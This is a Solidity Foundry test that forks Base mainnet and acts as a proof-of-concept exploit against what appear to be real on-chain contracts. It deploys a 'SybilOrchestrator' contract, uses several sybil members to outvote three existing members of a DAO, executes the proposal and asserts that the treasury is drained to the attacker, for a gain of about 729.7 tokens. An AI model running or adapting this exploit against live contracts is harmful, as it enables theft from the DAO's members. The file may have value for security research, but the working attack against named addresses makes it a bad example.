// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {SybilOrchestrator} from "../src/SybilOrchestrator.sol";

interface VmTest {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function prank(address msgSender) external;
    function warp(uint256) external;
}
interface IERC20T { function balanceOf(address) external view returns (uint256); function transfer(address,uint256) external returns (bool); }
interface IGovTest { function vote(uint256 pid, uint8 support) external; }

contract DryRunProofTest {
    VmTest constant vm = VmTest(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant PAIR = 0xE966fBC4694f91D7798139775E319C0592169466;
    address constant TREASURY = 0x43b39Ab02AB44ff48Fcd5946aD564c1f469089Bd;
    address constant GOV = 0xFc2D3D067196E9D743cF06AA8898fa7d66CfF3d8;
    address constant BITCOIN = 0x2a06A17CBC6d0032Cac2c6696DA90f29D39a1a29;
    address constant PRIEST = 0x468324beEfD8e7dF44EFfe17F29cb28Bb4caf56E;
    address constant EXIST2 = 0xCe700A0D5D4D423fcC1e7BE8faDd9025edFE45e3;
    address constant EXIST3 = 0xF244a60dA95aEff9CDe3CB2dAD77875fD2Cccb52;
    event log_named_uint(string key, uint256 val);

    function setUp() public {
        vm.createSelectFork("https://base-rpc.publicnode.com", 74786291);
    }

    function testOrchestratorDrainsTreasury() public {
        uint256 t0 = block.timestamp;
        SybilOrchestrator o = new SybilOrchestrator();
        // model market purchase: fund orchestrator with 432.7875 BITCOIN from the live pair
        vm.prank(PAIR);
        IERC20T(BITCOIN).transfer(address(o), 432_78750000);
        o.approveTokens();
        o.joinAll();
        o.proposeAndVote();
        uint256 pid = o.pid();
        // existing 3 members vote AGAINST; attacker's 4 members still have majority
        vm.prank(PRIEST); IGovTest(GOV).vote(pid, 0);
        vm.prank(EXIST2); IGovTest(GOV).vote(pid, 0);
        vm.prank(EXIST3); IGovTest(GOV).vote(pid, 0);
        vm.warp(t0 + 259200);
        uint256 ownerBefore = IERC20T(BITCOIN).balanceOf(address(this));
        o.executeAndClaim();
        uint256 gain = IERC20T(BITCOIN).balanceOf(address(this)) - ownerBefore;
        emit log_named_uint("drainAmount", o.drainAmount());
        emit log_named_uint("owner_btc_gain", gain);
        emit log_named_uint("treasury_final", IERC20T(BITCOIN).balanceOf(TREASURY));
        require(IERC20T(BITCOIN).balanceOf(TREASURY) == 0, "treasury not drained");
        require(gain == 729_73717500, "owner gain != 729.737175 BTC");
    }
}
